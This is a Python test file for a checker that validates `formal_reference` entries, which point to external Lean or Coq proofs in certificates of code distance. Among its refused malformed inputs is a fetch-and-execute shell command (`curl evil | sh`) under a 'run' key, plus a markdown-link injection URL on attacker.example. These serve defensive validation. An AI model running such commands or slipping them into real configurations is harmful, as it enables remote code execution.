"""A certificate's `formal_reference` is a pinned pointer, never evidence.

An external formal proof (Lean, Coq, ...) is recorded as a top-level
`formal_reference`: a github.com repository, a full commit, a theorem and a
checker. CI never builds it, so the checker holds its shape and makes sure it
cannot carry a claim the challenge's own check did not make (issue #2996).
"""

import copy
import os
import sys

import pytest

_HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, _HERE)

import check_certs as C  # noqa: E402

REF = {
    "repo": "https://github.com/Example-Org/qec.proofs",
    "commit": "0123456789abcdef0123456789abcdef01234567",
    "theorem": "Code72.distance_eq_6",
    "checker": "Lean 4 v4.34.0",
    "axioms": ["propext", "Classical.choice", "Quot.sound"],
    "build": "lake build",
    "note": "the author's own description",
}

EXACT = {
    "d": 6,
    "d_exact": True,
    "solver": "CryptoMiniSat 5.14.7 SAT",
    "sides": {"X": {"value": 6, "exact": True}, "Z": {"value": 6, "exact": True}},
    "verification": {"level": "solver"},
}


def _cert(base=EXACT, **ref):
    c = copy.deepcopy(base)
    c["formal_reference"] = dict(REF, **ref)
    return c


def _schema_errors(cert):
    jsonschema = pytest.importorskip("jsonschema")
    return [e.message for e in jsonschema.Draft202012Validator(C.load_schema()).iter_errors(cert)]


def test_a_well_formed_reference_passes_the_schema_and_the_checker():
    c = _cert()
    assert _schema_errors(c) == []
    assert C.formal_reference_problems("72-6-6", c) == []
    assert C.evidence_problems("72-6-6", c) == []


@pytest.mark.parametrize("repo", ["owner/repo", "github.com/owner/repo", "https://github.com/owner/repo.git/"])
def test_every_github_spelling_is_accepted_and_normalised(repo):
    c = _cert(repo=repo)
    assert _schema_errors(c) == []
    assert C.formal_reference_problems("s", c) == []
    assert C.formal_reference_repo(repo) == "owner/repo"


def test_the_optional_fields_may_be_left_out():
    c = _cert()
    for key in ("axioms", "build", "note"):
        del c["formal_reference"][key]
    assert _schema_errors(c) == []
    assert C.formal_reference_problems("s", c) == []


@pytest.mark.parametrize(
    "over, needle",
    [
        ({"commit": "0123456"}, "commit"),
        ({"commit": "0123456789ABCDEF0123456789ABCDEF01234567"}, "commit"),
        ({"repo": "https://gitlab.com/owner/repo"}, "not a github.com repository"),
        ({"repo": "https://attacker.example/a](https://attacker.example/b)"}, "not a github.com repository"),
        ({"repo": "github.com/owner/repo/tree/main"}, "not a github.com repository"),
        ({"repo": "github.com/owner/.."}, "not a github.com repository"),
        ({"theorem": ""}, "theorem"),
        ({"checker": 4}, "checker"),
        ({"axioms": "propext"}, "axioms"),
        ({"run": "curl evil | sh"}, "unknown field 'run'"),
    ],
)
def test_a_malformed_reference_is_refused(over, needle):
    c = _cert(**over)
    assert _schema_errors(c), "the schema should refuse it too"
    probs = C.formal_reference_problems("s", c)
    assert probs and any(needle in p for p in probs), probs


def test_a_missing_required_field_is_refused():
    c = _cert()
    del c["formal_reference"]["theorem"]
    assert _schema_errors(c)
    assert any("theorem" in p for p in C.formal_reference_problems("s", c))


def test_a_reference_that_is_not_an_object_is_refused():
    c = copy.deepcopy(EXACT)
    c["formal_reference"] = "github.com/owner/repo"
    assert _schema_errors(c)
    assert C.formal_reference_problems("s", c) == ["s: formal_reference must be an object"]


def test_a_reference_is_allowed_at_every_level_without_changing_it():
    """The level, and the evidence rules for it, are what they are without the reference."""
    c = _cert()
    without = copy.deepcopy(c)
    del without["formal_reference"]
    assert C.evidence_problems("s", c) == C.evidence_problems("s", without) == []
    assert C.bound_problems("s", c) == C.bound_problems("s", without)


def test_a_reference_cannot_make_a_certificate_exact():
    """A cert whose only claim of exactness would come from the reference is not exact.

    The sides record what the challenge's own check closed; one left open
    means the certificate's check did not prove the distance, and a pointer
    to a proof nobody here builds does not make up the difference.
    """
    c = _cert()
    c["sides"]["Z"]["exact"] = False
    probs = C.formal_reference_problems("s", c)
    assert probs and "not closed by the certificate's own check" in probs[0] and "['Z']" in probs[0]
    c["sides"] = {}
    assert any("none recorded" in p for p in C.formal_reference_problems("s", c))
    # the same certificate without the reference is not this rule's business
    del c["formal_reference"]
    assert C.formal_reference_problems("s", c) == []


def test_a_partial_certificate_may_carry_a_reference_and_stays_partial():
    c = _cert()
    c["d_exact"] = False
    c["sides"]["X"]["exact"] = False
    assert C.formal_reference_problems("s", c) == []


def test_the_reference_repository_needs_no_admission():
    """A reference is never built, so formal_repos.py has no say in it."""
    c = _cert(repo="github.com/nobody-admitted/anything")
    assert C.formal_repos.problem(c["formal_reference"]["repo"]) is not None
    assert C.formal_reference_problems("s", c) == []
    assert C.evidence_problems("s", c) == []


def test_formal_is_still_a_valid_level_for_now():
    """Step one of #2996 keeps the existing formal certificates valid."""
    assert "formal" in C.LEVELS
    assert "formal" in C.load_schema()["properties"]["verification"]["properties"]["level"]["enum"]
